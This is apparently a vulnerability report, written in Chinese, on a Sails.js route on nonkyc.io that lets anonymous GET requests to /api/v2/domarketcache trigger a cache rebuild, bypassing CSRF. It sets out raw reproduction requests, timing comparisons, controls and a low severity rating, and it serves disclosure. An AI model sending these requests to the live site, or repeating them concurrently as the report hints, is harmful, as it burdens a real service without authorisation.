# nonkyc.io 主站 Sails GET /api/v2/domarketcache 匿名触发缓存重建

## 结论

主站 Sails.js 把「缓存重建」这一**写语义动作**挂到了 **GET** `/api/v2/domarketcache` 上。
任意匿名者（无账号、无 Cookie、无 CSRF token）请求即得 `200 "ok"`，服务端耗时比只读基线稳定多约 1.7s。
同路径 **POST** 被 CSRF 中间件 403 —— 说明「GET 路由挂载」是唯一免 CSRF 的触发面，属路由挂载缺陷导致非预期状态变更可被匿名者反复触发。

未观测到业务降级、数据回吐或缓存结构不一致，定级 **low**（不夸大）。
注意：缓存重建内部状态未直接观测，「执行了重建」是据动作名 + 耗时差的推断。

## 前置条件

- 目标主站为 Sails.js：`/` 响应 `Set-Cookie: sails.sid=...`，body 含 `window.SAILS_LOCALS = { _csrf: '...' }`。
- 443 可达，且 `/api/v2/` 不在 Cloudflare 托管挑战覆盖内（本例该路径直接 GET 即可，不被 challenge）。
- 零账号、零 Cookie、零 Token。
- 执行机有系统代理 / TUN / MITM 时**必须** `curl --noproxy '*'`（否则响应被代答或改写 = 假阴性）。
- 请求串行，触发间隔 ≥5s，**不要并发**（这是写语义动作）。

## 复现步骤（原始请求记录）

### [0] 基线：随机未挂载路径（排除通配路由 / CF 伪 200）

```
GET /api/v2/zzq_domarketcache13294 HTTP/1.1
Host: nonkyc.io
User-Agent: $ARTEX_UA
Accept: */*
```

响应：`HTTP 404`，9B `Not Found`，sha 0019dfc4
→ 证明 `/api/v2/*` 不是通配路由，200 是有 handler 的。

### [1] 阳性：匿名、无 CSRF 触发写语义动作

```
GET /api/v2/domarketcache HTTP/1.1
Host: nonkyc.io
User-Agent: $ARTEX_UA
Accept: */*
（无 Cookie，无 X-CSRF-Token，无 _csrf）
```

响应：`HTTP 200`
```
content-type: application/json
Content-Length: 4
body: "ok"
耗时: 3.120s
```

### [2] 说明应用确实启用了会话与 CSRF（本次刻意不取用、不发送）

```
GET / HTTP/1.1
Host: nonkyc.io
User-Agent: $ARTEX_UA
Accept: */*
```

响应：`HTTP 200`，119209B，`Set-Cookie: sails.sid=...`
body 含 `window.SAILS_LOCALS = { _csrf: '...' }`

### [3] 仅持匿名会话同样放行（仍不带 _csrf）

```
GET /api/v2/domarketcache HTTP/1.1
Host: nonkyc.io
User-Agent: $ARTEX_UA
Cookie: sails.sid=<匿名会话>
（不带 _csrf）
```

响应：`HTTP 200`，4B `"ok"`，3.161s
→ 不需要任何已认证身份，任意匿名会话或零会话均可。

### [4] 阴性对照：CSRF 中间件对非 GET 生效

```
POST /api/v2/domarketcache HTTP/1.1
Host: nonkyc.io
User-Agent: $ARTEX_UA
Content-Type: application/json
Content-Length: 0
（无 Cookie，无 CSRF）
```

响应：`HTTP 403`，9B `Forbidden`
→ POST 走 CSRF 校验被拦，GET 是唯一免 CSRF 的触发路径。

### [5] 影响测量：触发前后业务面一致性

```
GET /api/v2/market/list?limit=2 HTTP/1.1
Host: nonkyc.io
User-Agent: $ARTEX_UA
（触发前 2 次 / 触发后 2 次）
```

- 触发前 2 次：200 / 1040B，sha 596a4b00，t=1.530 / 1.396
- 触发后 2 次：200 / 1040B，sha ad0b5c94，t=1.335 / 1.435，**post1 = post2 逐字节一致**
- 差异仅 `changePct -1.56→-1.54`、`volumeUsd 4428006.9→4428710.3` 等实时行情字段，无结构变化 / 无错误 / 无空包。

### 耗时对照（关键判据）

| 端点 | 耗时 |
|---|---|
| `GET /api/v2/market/list?limit=2`（只读基线，均值） | 1.424s |
| `GET /api/v2/domarketcache`（匿名触发） | 3.120s / 3.161s |

稳定多约 **1.7s**，与服务端执行缓存重建的开销一致。

## 判据汇总（缺一不成立）

1. 随机路径 → 404 / 9B（排除通配路由与伪 200）。
2. 匿名 GET `/api/v2/domarketcache` → 200 + `content-type: application/json` + 4B `"ok"`。
3. 耗时比同主机只读端点稳定多约 1.7s（本例 3.1s vs 1.4s）。
4. 同路径 POST → 403（证明 CSRF 存在且只对非 GET 生效，GET 挂载是缺陷本身）。
5. 触发前后业务只读端点逐字节一致（证明影响面仅为服务端资源占用）。

## 失败 / 误判常见原因

- **403 而不是 200**：该路径被 CF 路径规则/挑战包装；换主站（api/ws/mobileapi 子域同路径本例均为 404-0B，只有主站 Sails 面存在）；或 API 面已下线。
- **走了 MITM/代理**：耗时与 body 被改写，出现假阴性或假 200。必须 `--noproxy '*'`。
- **只看状态码**：body 只有 4 字节 `"ok"`，无法单独证明执行了重建；必须配合耗时差 + POST 403 + 随机路径 404。
- **误夸大**：本例 3 次触发无 429、无限速、无业务降级 → low。若要升级应另行测试并发下的重建放大效应（不在本条结论内）。

## 出现范围

仅主站 `https://nonkyc.io`（Sails）。`api.nonkyc.io` / `mobileapi.nonkyc.io` / `ws.nonkyc.io` 同路径均 404-0B —— 这是主站 Sails 面独有的路由挂载。